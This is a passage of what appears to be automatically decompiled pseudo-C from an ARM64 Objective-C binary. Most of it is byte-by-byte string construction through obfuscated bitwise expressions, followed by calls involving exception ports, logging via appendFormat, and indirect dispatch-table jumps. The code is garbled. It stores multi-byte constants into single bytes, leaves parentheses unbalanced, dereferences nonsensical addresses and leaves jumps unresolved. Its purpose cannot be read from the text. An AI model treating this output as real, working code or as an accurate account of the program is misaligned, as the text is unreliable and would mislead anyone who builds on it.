    *(uint8_t *)(0x101fa0e10 + 0x6f) = 0xd6 & (0x2f | ~ 0x46);  /* 0x1013d16c4 */
    *(uint8_t *)(0x101fa0e10 + 0x70) = 0x6e;  /* 0x1013d16d4 */
    *(uint8_t *)(0x101fa0e10 + 0x71) = 0x73;  /* 0x1013d16e8 */
    *(uint8_t *)(0x101fa0e10 + 0x72) = 0x3 | (0x9c & ~ 0xf);  /* 0x1013d1708 */
    *(uint8_t *)(0x101fa0e10 + 0x73) = 0x5f;  /* 0x1013d1718 */
    *(uint8_t *)(0x101fa0e10 + 0x74) = 0x97;  /* 0x1013d1730 */
    *(uint8_t *)(0x101fa0e10 + 0x75) = 0x1111116c;  /* 0x1013d173c */
    *(uint8_t *)(0x101fa0e10 + 0x76) = 0x61;  /* 0x1013d174c */
    *(uint8_t *)(0x101fa0e10 + 0x77) = 0x67;  /* 0x1013d1758 */
    *(uint8_t *)(0x101fa0e10 + 0x78) = (0xa8 & ~ 0xdb) | 0x53;  /* 0x1013d176c */
    *(uint8_t *)(0x101fa0e10 + 0x79) = 0x3d;  /* 0x1013d177c */
    *(uint8_t *)(0x101fa0e10 + 0x7a) = 0xffffff30;  /* 0x1013d1788 */
    *(uint8_t *)(0x101fa0e10 + 0x7b) = 0x78;  /* 0x1013d17a0 */
    *(uint8_t *)(0x101fa0e10 + 0x7c) = (0x60 & ~ 0x45) | 0x5;  /* 0x1013d17ac */
    *(uint8_t *)(0x101fa0e10 + 0x7d) = (0x32 | ~ 0xb5) & 0xfd;  /* 0x1013d17c8 */
    *(uint8_t *)(0x101fa0e10 + 0x7e) = (0xa7 | ~ 0x78) & 0x78;  /* 0x1013d17e4 */
    *(uint8_t *)(0x101fa0e10 + 0x7f) = 0x63;  /* 0x1013d17f4 */
    *(uint8_t *)(0x101fa0e10 + 0x80) = 0x61;  /* 0x1013d1804 */
    *(uint8_t *)(0x101fa0e10 + 0x81) = (0xdc | ~ 0x4f) & 0x6f;  /* 0x1013d181c */
    *(uint8_t *)(0x101fa0e10 + 0x82) = 0x6c;  /* 0x1013d182c */
    *(uint8_t *)(0x101fa0e10 + 0x83) = (0xb & ~ 0x54) | 0x54;  /* 0x1013d1854 */
    *(uint8_t *)(0x101fa0e10 + 0x84) = 0x70;  /* 0x1013d1864 */
    *(uint8_t *)(0x101fa0e10 + 0x85) = (0x14 & ~ 0x77) | 0x63;  /* 0x1013d1870 */
    /* 0x1013d187c: bfxil w11, w10, #0, #4 */
    *(uint8_t *)(0x101fa0e10 + 0x86) = 0xcd;  /* 0x1013d1880 */
    *(uint8_t *)(0x101fa0e10 + 0x87) = (0xb1 & ~ 0x81) | 0x0;  /* 0x1013d1898 */
    *(uint8_t *)(0x101fa0e10 + 0x88) = 0x78;  /* 0x1013d18a8 */
    *(uint8_t *)(0x101fa0e10 + 0x89) = 0x25;  /* 0x1013d18b0 */
    *(uint8_t *)(0x101fa0e10 + 0x8a) = 0x6c;  /* 0x1013d18c0 */
    *(uint8_t *)(0x101fa0e10 + 0x8b) = (0xe6 & ~ 0x8a) | 0x8;  /* 0x1013d18dc */
    *(uint8_t *)(0x101fa0e10 + 0x8c) = (0x98 | ~ 0x1f) & 0x7f;  /* 0x1013d18f8 */
    *(uint8_t *)(0x101fa0e10 + 0x8d) = 0x20;  /* 0x1013d1904 */
    *(uint8_t *)(0x101fa0e10 + 0x8e) = 0x77;  /* 0x1013d191c */
    *(uint8_t *)(0x101fa0e10 + 0x8f) = 0x61;  /* 0x1013d192c */
    *(uint8_t *)(0x101fa0e10 + 0x90) = 0x77;  /* 0x1013d193c */
    *(uint8_t *)(0x101fa0e10 + 0x91) = (0xb5 & ~ 0xea) | 0x4a;  /* 0x1013d1958 */
    *(uint8_t *)(0x101fa0e10 + 0x92) = 0xffffff63;  /* 0x1013d1964 */
    *(uint8_t *)(0x101fa0e10 + 0x93) = 0x61;  /* 0x1013d1974 */
    *(uint8_t *)(0x101fa0e10 + 0x94) = 0x6c;  /* 0x1013d1980 */
    *(uint8_t *)(0x101fa0e10 + 0x95) = 0x6c;  /* 0x1013d1998 */
    *(uint8_t *)(0x101fa0e10 + 0x96) = 0xffffff5f;  /* 0x1013d19a4 */
    *(uint8_t *)(0x101fa0e10 + 0x97) = (0xd7 & ~ 0x39) | 0x28 ^ 0x9e;  /* 0x1013d19bc */
    *(uint8_t *)(0x101fa0e10 + 0x98) = 0x63;  /* 0x1013d19c8 */
    *(uint8_t *)(0x101fa0e10 + 0x99) = 0xa4;  /* 0x1013d19f0 */
    *(uint8_t *)(0x101fa0e10 + 0x9a) = 0xc3;  /* 0x1013d1a0c */
    *(uint8_t *)(0x101fa0e10 + 0x9b) = (0x9b & ~ 0xe3) | 0x60;  /* 0x1013d1a1c */
    *(uint8_t *)(0x101fa0e10 + 0x9c) = (0x61 & ~ 0x44) | 0x4;  /* 0x1013d1a38 */
    *(uint8_t *)(0x101fa0e10 + 0x9d) = 0x6c;  /* 0x1013d1a48 */
    *(uint8_t *)(0x101fa0e10 + 0x9e) = 0x6e;  /* 0x1013d1a60 */
    *(uint8_t *)(0x101fa0e10 + 0x9f) = 0x79;  /* 0x1013d1a78 */
    *(uint8_t *)(0x101fa0e10 + 0xa0) = 0x33333320;  /* 0x1013d1a84 */
    *(uint8_t *)(0x101fa0e10 + 0xa1) = (0x3c & ~ 0x97) | 0x83 ^ 0xc8;  /* 0x1013d1aa0 */
    *(uint8_t *)(0x101fa0e10 + 0xa2) = 0x61;  /* 0x1013d1ab0 */
    *(uint8_t *)(0x101fa0e10 + 0xa3) = 0x6c;  /* 0x1013d1ac0 */
    *(uint8_t *)(0x101fa0e10 + 0xa4) = (0x38 & ~ 0xb3) | 0x83 ^ 0xffffffe7;  /* 0x1013d1ad8 */
    *(uint8_t *)(0x101fa0e10 + 0xa5) = (0x76 & ~ 0x29) | 0x9;  /* 0x1013d1af4 */
    *(uint8_t *)(0x101fa0e10 + 0xa6) = (0x1c & ~ 0x70) | 0x60;  /* 0x1013d1b14 */
    *(uint8_t *)(0x101fa0e10 + 0xa7) = 0x72;  /* 0x1013d1b24 */
    *(uint8_t *)(0x101fa0e10 + 0xa8) = 0x82;  /* 0x1013d1b38 */
    *(uint8_t *)(0x101fa0e10 + 0xa9) = 0x30;  /* 0x1013d1b48 */
    *(uint8_t *)(0x101fa0e10 + 0xaa) = 0x78;  /* 0x1013d1b54 */
    *(uint8_t *)(0x101fa0e10 + 0xab) = 0x25;  /* 0x1013d1b60 */
    *(uint8_t *)(0x101fa0e10 + 0xac) = 0x8f;  /* 0x1013d1b78 */
    *(uint8_t *)(0x101fa0e10 + 0xad) = 0x6c;  /* 0x1013d1b84 */
    *(uint8_t *)(0x101fa0e10 + 0xae) = 0x7d;  /* 0x1013d1b9c */
    *(uint8_t *)(0x101fa0e10 + 0xaf) = 0x20;  /* 0x1013d1bac */
    *(uint8_t *)(0x101fa0e10 + 0xb0) = 0xffffff72;  /* 0x1013d1bb8 */
    *(uint8_t *)(0x101fa0e10 + 0xb1) = (0x31 & ~ 0x50) | 0x40;  /* 0x1013d1bd4 */
    *(uint8_t *)(0x101fa0e10 + 0xb2) = 0x77;  /* 0x1013d1be0 */
    *(uint8_t *)(0x101fa0e10 + 0xb3) = 0x5f;  /* 0x1013d1bec */
    *(uint8_t *)(0x101fa0e10 + 0xb4) = 0x67;  /* 0x1013d1c00 */
    *(uint8_t *)(0x101fa0e10 + 0xb5) = (0x4d & ~ 0x2c) | 0x20;  /* 0x1013d1c1c */
    *(uint8_t *)(0x101fa0e10 + 0xb6) = 0x6c;  /* 0x1013d1c28 */
    *(uint8_t *)(0x101fa0e10 + 0xb7) = 0x6c;  /* 0x1013d1c38 */
    *(uint8_t *)(0x101fa0e10 + 0xb8) = 0x82;  /* 0x1013d1c54 */
    *(uint8_t *)(0x101fa0e10 + 0xb9) = (0x8b & ~ 0xe7) | 0x64;  /* 0x1013d1c70 */
    *(uint8_t *)(0x101fa0e10 + 0xba) = 0x84 | (0x39 & ~ 0xb4);  /* 0x1013d1c90 */
    *(uint8_t *)(0x101fa0e10 + 0xbb) = 0x3d;  /* 0x1013d1ca0 */
    *(uint8_t *)(0x101fa0e10 + 0xbc) = (0x16 & ~ 0x26) | 0x20;  /* 0x1013d1cbc */
    *(uint8_t *)(0x101fa0e10 + 0xbd) = 0x78;  /* 0x1013d1cc8 */
    *(uint8_t *)(0x101fa0e10 + 0xbe) = 0x25;  /* 0x1013d1ce0 */
    *(uint8_t *)(0x101fa0e10 + 0xbf) = 0x6c;  /* 0x1013d1cf0 */
    *(uint8_t *)(0x101fa0e10 + 0xc0) = 0xffffffffffffffef;  /* 0x1013d1d04 */
    *(uint8_t *)(0x101fa0e10 + 0xc1) = (0x94 | ~ 0x13) & 0x7b;  /* 0x1013d1d14 */
    *(uint8_t *)(0x101fa0e10 + 0xc2) = 0x6b;  /* 0x1013d1d34 */
    *(uint8_t *)(0x101fa0e10 + 0xc3) = 0xffffff63;  /* 0x1013d1d40 */
    *(uint8_t *)(0x101fa0e10 + 0xc4) = (0x8e & ~ 0xbf) | 0x31 ^ 0x50;  /* 0x1013d1d64 */
    *(uint8_t *)(0x101fa0e10 + 0xc5) = (0x4d | ~ 0xde) & 0xfe;  /* 0x1013d1d70 */
    *(uint8_t *)(0x101fa0e10 + 0xc6) = 0x6e;  /* 0x1013d1d90 */
    *(uint8_t *)(0x101fa0e10 + 0xc7) = 0x5f;  /* 0x1013d1da0 */
    *(uint8_t *)(0x101fa0e10 + 0xc8) = 0x66;  /* 0x1013d1db0 */
    *(uint8_t *)(0x101fa0e10 + 0xc9) = 0x11 | (0xc6 & ~ 0x55);  /* 0x1013d1dc0 */
    *(uint8_t *)(0x101fa0e10 + 0xca) = 0xffffff61;  /* 0x1013d1dcc */
    *(uint8_t *)(0x101fa0e10 + 0xcb) = 0x67;  /* 0x1013d1ddc */
    *(uint8_t *)(0x101fa0e10 + 0xcc) = 0x73;  /* 0x1013d1de8 */
    *(uint8_t *)(0x101fa0e10 + 0xcd) = 0x82 | (0x70 & ~ 0xb2);  /* 0x1013d1e04 */
    *(uint8_t *)(0x101fa0e10 + 0xce) = 0x36;  /* 0x1013d1e1c */
    *(uint8_t *)(0x101fa0e10 + 0xcf) = 0x78;  /* 0x1013d1e2c */
    *(uint8_t *)(0x101fa0e10 + 0xd0) = 0xffffff25;  /* 0x1013d1e38 */
    *(uint8_t *)(0x101fa0e10 + 0xd1) = 0x78;  /* 0x1013d1e48 */
    *(uint8_t *)(0x101fa0e10 + 0xd2) = 0xa;  /* 0x1013d1e54 */
    *(uint8_t *)(0x101fa0e10 + 0xd3) = 0x2f;  /* 0x1013d1e6c */
    *(uint8_t *)(0x101fa0f7d) = (0x91 & ~ 0xe6) | 0x66 ^ 0x7;  /* 0x1013d1e98 */
    *(uint8_t *)(0x101fa0f7d + 0x1) = 0x61;  /* 0x1013d1ea8 */
    *(uint8_t *)(0x101fa0f7d + 0x2) = 0x63;  /* 0x1013d1eb8 */
    *(uint8_t *)(0x101fa0f7d + 0x3) = 0x69;  /* 0x1013d1ec4 */
    *(uint8_t *)(0x101fa0f7d + 0x4) = 0x61;  /* 0x1013d1ed0 */
    *(uint8_t *)(0x101fa0f7d + 0x5) = 0xffffff2d;  /* 0x1013d1edc */
    *(uint8_t *)(0x101fa0f7d + 0x6) = 0x72;  /* 0x1013d1ee8 */
    *(uint8_t *)(0x101fa0f7d + 0x7) = 0x65;  /* 0x1013d1ef8 */
    *(uint8_t *)(0x101fa0f7d + 0x8) = 0x75;  /* 0x1013d1f14 */
    *(uint8_t *)(0x101fa0f7d + 0x9) = 0xce & (0xb1 | ~ 0xc4);  /* 0x1013d1f38 */
    *(uint8_t *)(0x101fa0f7d + 0xa) = (0x75 & ~ 0x7) | 0x2;  /* 0x1013d1f44 */
    *(uint8_t *)(0x101fa0f7d + 0xb) = 0x6e;  /* 0x1013d1f64 */
    *(uint8_t *)(0x101fa0f7d + 0xc) = 0x0;  /* 0x1013d1f74 */
    *(uint8_t *)(0x101fa0fb0) = (0x4f & ~ 0x3f) | 0x30;  /* 0x1013d1f88 */
    *(uint8_t *)(0x101fa0fb0 + 0x1) = 0x73;  /* 0x1013d1f9c */
    *(uint8_t *)(0x101fa0fb0 + 0x2) = 0x6f;  /* 0x1013d1fac */
    *(uint8_t *)(0x101fa0fb0 + 0x3) = 0x62;  /* 0x1013d1fb8 */
    *(uint8_t *)(0x101fa0fb0 + 0x4) = 0x65;  /* 0x1013d1fc8 */
    *(uint8_t *)(0x101fa0fb0 + 0x5) = 0xffffff3a;  /* 0x1013d1fd4 */
    *(uint8_t *)(0x101fa0fb0 + 0x6) = 0x73;  /* 0x1013d1fec */
    *(uint8_t *)(0x101fa0fb0 + 0x7) = 0x72;  /* 0x1013d1ffc */
    *(uint8_t *)(0x101fa0fb0 + 0x8) = 0x65;  /* 0x1013d200c */
    *(uint8_t *)(0x101fa0fb0 + 0x9) = 0x70;  /* 0x1013d2018 */
    *(uint8_t *)(0x101fa0fb0 + 0xa) = 0x6c;  /* 0x1013d2024 */
    *(uint8_t *)(0x101fa0fb0 + 0xb) = 0x79;  /* 0x1013d2034 */
    *(uint8_t *)(0x101fa0fb0 + 0xc) = (0x7b & ~ 0x4f) | 0x4 ^ 0x6b;  /* 0x1013d2050 */
    *(uint8_t *)(0x101fa0fb0 + 0xd) = (0xa3 & ~ 0xd7) | 0x54;  /* 0x1013d206c */
    *(uint8_t *)(0x101fa0fb0 + 0xe) = 0x6f;  /* 0x1013d2088 */
    *(uint8_t *)(0x101fa0fb0 + 0xf) = 0x90;  /* 0x1013d20a8 */
    *(uint8_t *)(0x101fa0fb0 + 0x10) = (0xc6 & ~ 0x67) | 0x21 ^ 0xc6;  /* 0x1013d20b8 */
    *(uint8_t *)(0x101fa0fb0 + 0x11) = 0x82 | (0x7c & ~ 0xe2);  /* 0x1013d20cc */
    *(uint8_t *)(0x101fa0fb0 + 0x12) = 0x64;  /* 0x1013d20d8 */
    *(uint8_t *)(0x101fa0fb0 + 0x13) = 0xffffff67;  /* 0x1013d20e4 */
    *(uint8_t *)(0x101fa0fb0 + 0x14) = 0xffffff65;  /* 0x1013d20f0 */
    *(uint8_t *)(0x101fa0fb0 + 0x15) = 0x74;  /* 0x1013d2100 */
    *(uint8_t *)(0x101fa0fb0 + 0x16) = 0x3d;  /* 0x1013d210c */
    *(uint8_t *)(0x101fa0fb0 + 0x17) = 0x25;  /* 0x1013d2120 */
    *(uint8_t *)(0x101fa0fb0 + 0x18) = 0x64;  /* 0x1013d212c */
    *(uint8_t *)(0x101fa0fb0 + 0x19) = 0xa;  /* 0x1013d2138 */
    *(uint8_t *)(0x101fa0fb0 + 0x1a) = 0x3d;  /* 0x1013d2158 */
    *(uint8_t *)(0x101fa0f10) = 0x70;  /* 0x1013d216c */
    *(uint8_t *)(0x101fa0f10 + 0x1) = 0x7e;  /* 0x1013d2184 */
    *(uint8_t *)(0x101fa0f10 + 0x2) = 0x6f;  /* 0x1013d2194 */
    *(uint8_t *)(0x101fa0f10 + 0x3) = 0x62;  /* 0x1013d21ac */
    *(uint8_t *)(0x101fa0f10 + 0x4) = 0x9e & (0x63 | ~ 0x6);  /* 0x1013d21cc */
    *(uint8_t *)(0x101fa0f10 + 0x5) = 0x3a;  /* 0x1013d21e4 */
    *(uint8_t *)(0x101fa0f10 + 0x6) = 0x19 | (0xc6 & ~ 0x19);  /* 0x1013d21f4 */
    *(uint8_t *)(0x101fa0f10 + 0x7) = 0xbb & (0xcd | ~ 0xab);  /* 0x1013d2218 */
    *(uint8_t *)(0x101fa0f10 + 0x8) = 0x69;  /* 0x1013d2224 */
    *(uint8_t *)(0x101fa0f10 + 0x9) = (0x30 & ~ 0x5e) | 0x4e;  /* 0x1013d2238 */
    *(uint8_t *)(0x101fa0f10 + 0xa) = 0xaaaaaa64;  /* 0x1013d2244 */
    *(uint8_t *)(0x101fa0f10 + 0xb) = 0x70;  /* 0x1013d2250 */
    *(uint8_t *)(0x101fa0f10 + 0xc) = 0x61;  /* 0x1013d225c */
    *(uint8_t *)(0x101fa0f10 + 0xd) = 0x63;  /* 0x1013d226c */
    *(uint8_t *)(0x101fa0f10 + 0xe) = 0xffffff69;  /* 0x1013d2284 */
    *(uint8_t *)(0x101fa0f10 + 0xf) = 0x61;  /* 0x1013d2290 */
    *(uint8_t *)(0x101fa0f10 + 0x10) = 0x20;  /* 0x1013d22a0 */
    *(uint8_t *)(0x101fa0f10 + 0x11) = (0xb3 & ~ 0xbb) | 0x8 ^ 0x6e;  /* 0x1013d22b0 */
    *(uint8_t *)(0x101fa0f10 + 0x12) = 0x61;  /* 0x1013d22c0 */
    *(uint8_t *)(0x101fa0f10 + 0x13) = 0x69;  /* 0x1013d22d0 */
    *(uint8_t *)(0x101fa0f10 + 0x14) = 0x7f;  /* 0x1013d22ec */
    *(uint8_t *)(0x101fa0f10 + 0x15) = 0x9a;  /* 0x1013d2304 */
    *(uint8_t *)(0x101fa0f10 + 0x16) = 0x6d;  /* 0x1013d2320 */
    *(uint8_t *)(0x101fa0f10 + 0x17) = 0xf;  /* 0x1013d2328 */
    *(uint8_t *)(0x101fa0f10 + 0x18) = 0x43;  /* 0x1013d2338 */
    *(uint8_t *)(0x101fa0d29) = 0x6d;  /* 0x1013d2368 */
    *(uint8_t *)(0x101fa0d29 + 0x1) = 0x72;  /* 0x1013d2374 */
    *(uint8_t *)(0x101fa0d29 + 0x2) = 0x7e;  /* 0x1013d2388 */
    *(uint64_t *)(0x102083f58) = 0x1;  /* 0x1013d2390 */
    _objc_retain(0x5e);  /* 0x1013d23b0 */
    /* 0x1013d23b8: ccmp x25, #0, #4, ne */
    *(uint64_t *)(frame + 0x27c) = 0x1;  /* 0x1013d23c4 */
    goto L_1013d23d8;  /* dispatch[1] */  /* 0x1013d23d4 */
    uint64_t t_23dc = sub_1013bc414(0, 0x15, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d23dc */
    uint64_t t_23f4 = sub_1013bbf58(*(uint64_t *)(0x101930000 + 0xf28), 0x15, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d23f4 */
    uint64_t t_2408 = sub_1013bbfac(0x101fa0d23, 0x15, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d2408 */
    uint64_t t_2428 = sub_1013bbfac(0x101fa0d23, 0x15, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d2428 */
    uint64_t t_2434 = sub_1013bbf6c((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, t_2428, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d2434 */
    *(uint64_t *)(frame + 0x120) = t_2434;  /* 0x1013d2438 */
    uint64_t t_2444 = sub_1013bbfac(0x101fa0d29, t_2428, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d2444 */
    uint64_t t_2450 = sub_1013bbf6c((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, t_2444, 0xb0, 0xb4, 0xb1, 0x6e);  /* 0x1013d2450 */
    *(uint64_t *)(frame + 0x118) = t_2450;  /* 0x1013d2454 */
    uint64_t t_2468 = (uint64_t)_memcpy(frame + 0x0, 0xb5, 0x110);  /* 0x1013d2468 */
    uint64_t t_2478 = (uint64_t)_memcpy((frame + 0x0) - 0x110, 0xb5, 0x110);  /* 0x1013d2478 */
    uint64_t t_2484 = sub_1013bbf58(t_23dc, 0xb5, 0x110, 0xb4, 0xb1, 0x6e);  /* 0x1013d2484 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_2484;  /* 0x1013d248c */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10c) = *(uint32_t *)(0x75 + 0x14c);  /* 0x1013d2498 */
    uint64_t t_249c = sub_1013bbf58(t_2484, 0xb5, 0x110, 0xb4, 0xb1, 0x6e);  /* 0x1013d249c */
    uint64_t t_24a8 = sub_1013bbf58(0x201, 0xb5, 0x110, 0xb4, 0xb1, 0x6e);  /* 0x1013d24a8 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + 0x60) = t_24a8;  /* 0x1013d24b8 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + 0x68) = *(uint32_t *)(0x75 + 0x14c);  /* 0x1013d24b8 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + 0x38) = *(uint64_t *)(frame + 0xa8);  /* 0x1013d24d0 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + 0x28) = (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1;  /* 0x1013d24d8 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + 0x30) = *(uint64_t *)(frame + 0xb0);  /* 0x1013d24d8 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160) = 0;  /* 0x1013d24fc */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + 0x8) = 0x101fa1110;  /* 0x1013d24fc */
    [*(uint32_t *)(0x75 + 0x14c) appendFormat:0x101fa1730];  /* 0x1013d2508 */
    *(uint64_t *)(frame + 0x26c) = (t_23dc == 0x0 ? 1 : 0);  /* 0x1013d2518 */
    if ((t_23dc == 0x0 ) goto L_1013d26c4;  /* 0x1013d2528 */
    goto L_1013d26c0;  /* 0x1013d2528 */
    *(uint64_t *)(frame + 0x22c) = ((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 == 0x0 ? 1 : 0);  /* 0x1013d2538 */
    uint64_t v8_2540 = dispatch_table_101fa5990[((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 == 0x0 ? 1 : 0)];  /* 0x1013d2540 */
    goto *(v8_2540);  /* unresolved indirect jump */  /* 0x1013d2548 */
    uint64_t t_2550 = sub_1013d2ae8((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, @selector(appendFormat:), 0x101fa1730, 0xb4, 0xb1, 0x6e);  /* 0x1013d2550 */
    uint64_t t_2558 = sub_1013e0f30((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1, @selector(appendFormat:), 0x101fa1730, 0xb4, 0xb1, 0x6e);  /* 0x1013d2558 */
    uint64_t t_2564 = sub_10100cb8c(exception, (frame + 0x0) - 0x110, 0x101fa1730, 0xb4, 0xb1, 0x6e);  /* 0x1013d2564 */
    [*(uint32_t *)(0x75 + 0x14c) appendFormat:0x101fa1790];  /* 0x1013d2580 */
    *(uint64_t *)(frame + 0x20c) = t_2564;  /* 0x1013d2588 */
    goto *(dispatch_101fa2ae0[t_2564]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013d25a0 */
    goto L_1013d2618;  /* 0x1013d25a4 */
L_1013d25a8:;
    [*(uint32_t *)(0x75 + 0x14c) appendString:0x101fa1750];  /* 0x1013d25bc */
    *(uint64_t *)(frame + 0x25c) = (t_2564 == 0x0 ? 1 : 0);  /* 0x1013d25cc */
    if ((t_2564 == 0x0 ) goto L_1013d28b8;  /* 0x1013d25dc */
    goto L_1013d2874;  /* 0x1013d25dc */
    uint64_t t_25e4 = sub_1013d2ae8(t_2564, @selector(appendString:), 0x101fa1750, 0xb4, 0xb1, 0x6e);  /* 0x1013d25e4 */
    uint64_t t_25ec = sub_1013e0f30(t_2564, @selector(appendString:), 0x101fa1750, 0xb4, 0xb1, 0x6e);  /* 0x1013d25ec */
    uint64_t t_25f8 = sub_10100cb8c(*(uint64_t *)(frame + 0x158), exceptionPort, 0x101fa1750, 0xb4, 0xb1, 0x6e);  /* 0x1013d25f8 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x160 + -0x10) = t_25f8;  /* 0x1013d25fc */
    [*(uint32_t *)(0x75 + 0x14c) appendFormat:0x101fa1770];  /* 0x1013d2610 */
L_1013d2618:;
L_1013d261c:;
    _objc_release(*(uint32_t *)(0x75 + 0x14c));  /* 0x1013d2620 */
    return 0x0;  /* 0x1013d2644 */
    /* 0x1013d2648: movi v0.2d, #0000000000000000 */
    *(uint64_t *)(t_23f4 + 0x140) = q0;  /* 0x1013d264c */
    *(uint64_t *)(t_23f4 + 0x148) = q0;  /* 0x1013d264c */
    *(uint64_t *)(t_23f4 + 0x120) = q0;  /* 0x1013d2650 */
    *(uint64_t *)(t_23f4 + 0x128) = q0;  /* 0x1013d2650 */
    *(uint64_t *)(t_23f4 + 0x100) = q0;  /* 0x1013d2654 */
    *(uint64_t *)(t_23f4 + 0x108) = q0;  /* 0x1013d2654 */
    *(uint64_t *)(t_23f4 + 0xe0) = q0;  /* 0x1013d2658 */
    *(uint64_t *)(t_23f4 + 0xe8) = q0;  /* 0x1013d2658 */
    *(uint64_t *)(t_23f4 + 0xc0) = q0;  /* 0x1013d265c */
    *(uint64_t *)(t_23f4 + 0xc8) = q0;  /* 0x1013d265c */
    *(uint64_t *)(t_23f4 + 0xa0) = q0;  /* 0x1013d2660 */
    *(uint64_t *)(t_23f4 + 0xa8) = q0;  /* 0x1013d2660 */
    *(uint64_t *)(t_23f4 + 0x80) = q0;  /* 0x1013d2664 */
    *(uint64_t *)(t_23f4 + 0x88) = q0;  /* 0x1013d2664 */
    *(uint64_t *)(t_23f4 + 0x60) = q0;  /* 0x1013d2668 */
    *(uint64_t *)(t_23f4 + 0x68) = q0;  /* 0x1013d2668 */
    *(uint64_t *)(t_23f4 + 0x40) = q0;  /* 0x1013d266c */
    *(uint64_t *)(t_23f4 + 0x48) = q0;  /* 0x1013d266c */
    *(uint64_t *)(t_23f4 + 0x20) = q0;  /* 0x1013d2670 */
    *(uint64_t *)(t_23f4 + 0x28) = q0;  /* 0x1013d2670 */
    *(uint64_t *)(t_23f4) = q0;  /* 0x1013d2674 */
    *(uint64_t *)(t_23f4 + 0x8) = q0;  /* 0x1013d2674 */
    uint64_t t_2688 = sub_10100cb50(*(uint32_t *)(frame + 0x158), t_23f4, 0x5dc, 0x0, 0xb1, 0x6e);  /* 0x1013d2688 */
    [*(uint32_t *)(0x75 + 0x14c) appendFormat:0x101fa17b0];  /* 0x1013d26a4 */
    *(uint64_t *)(frame + 0x22c) = t_2688;  /* 0x1013d26ac */
    goto *(dispatch_101fa2ae0[t_2688]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013d26bc */
    goto L_1013d2618;  /* 0x1013d26c0 */
L_1013d26c4:;
    *(uint64_t *)(frame + 0x168) = ((*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1 == 0x0 ? 1 : 0);  /* 0x1013d26cc */
    _objc_retain(*(uint32_t *)(0x75 + 0x14c));  /* 0x1013d26d4 */
    *(uint64_t *)(frame + 0x2d0) = (*(uint32_t *)(0x75 + 0x14c)) + (*(uint32_t *)(0x75 + 0x14c)) | 0xff000000 + 0x1;  /* 0x1013d26e8 */
    *(uint64_t *)(frame + 0x2d8) = firstPortAddr;  /* 0x1013d26e8 */
    *(uint64_t *)(frame + 0x2c0) = *(uint64_t *)(t_23f4 + 0x28);  /* 0x1013d26ec */
    *(uint64_t *)(frame + 0x2c8) = 0x101fa5970;  /* 0x1013d26ec */
    *(uint64_t *)(frame + 0x2b0) = 0x101fa0f7d;  /* 0x1013d26f8 */
    *(uint64_t *)(frame + 0x2b8) = *(uint32_t *)(t_23f4 + 0x20);  /* 0x1013d26f8 */
    id r_2708 = [0 appendFormat:0x101fa1810];  /* 0x1013d2708 */
    uint64_t t_2718 = sub_1013bbf58(t_2688, @selector(appendFormat:), 0x101fa1810, 0x0, 0xb1, 0x6e);  /* 0x1013d2718 */
    uint64_t t_272c = sub_1013bbf58((frame + 0x0) - 0x110, @selector(appendFormat:), 0x101fa1810, 0x0, 0xb1, 0x6e);  /* 0x1013d272c */
    *(uint64_t *)(frame + 0x2e8) = *(uint32_t *)(t_23f4 + 0x148);  /* 0x1013d2744 */
    *(uint64_t *)(frame + 0x2f0) = *(uint32_t *)(t_23f4 + 0x14c);  /* 0x1013d2744 */
    *(uint64_t *)(frame + 0x2d8) = *(uint64_t *)(t_23f4 + 0x138);  /* 0x1013d2748 */
    *(uint64_t *)(frame + 0x2e0) = *(uint64_t *)(t_23f4 + 0x128);  /* 0x1013d2748 */
    *(uint64_t *)(frame + 0x2c8) = (frame + 0x0) - 0x110;  /* 0x1013d274c */
    *(uint64_t *)(frame + 0x2d0) = t_272c;  /* 0x1013d274c */
    id r_276c = objc_msgSend(*(uint32_t *)(0x75 + 0x14c), t_2718);  /* 0x1013d276c */
    *(uint64_t *)(frame + 0x2e8) = *(uint64_t *)(t_23f4 + 0x70);  /* 0x1013d2784 */
    *(uint64_t *)(frame + 0x2f0) = *(uint64_t *)(t_23f4 + 0x128);  /* 0x1013d2784 */
    *(uint64_t *)(frame + 0x2d8) = *(uint32_t *)(t_23f4 + 0x60);  /* 0x1013d2788 */
    *(uint64_t *)(frame + 0x2c8) = *(uint32_t *)(t_23f4 + 0x60);  /* 0x1013d278c */
    *(uint64_t *)(frame + 0x2b8) = *(uint32_t *)(t_23f4 + 0x60);  /* 0x1013d2790 */
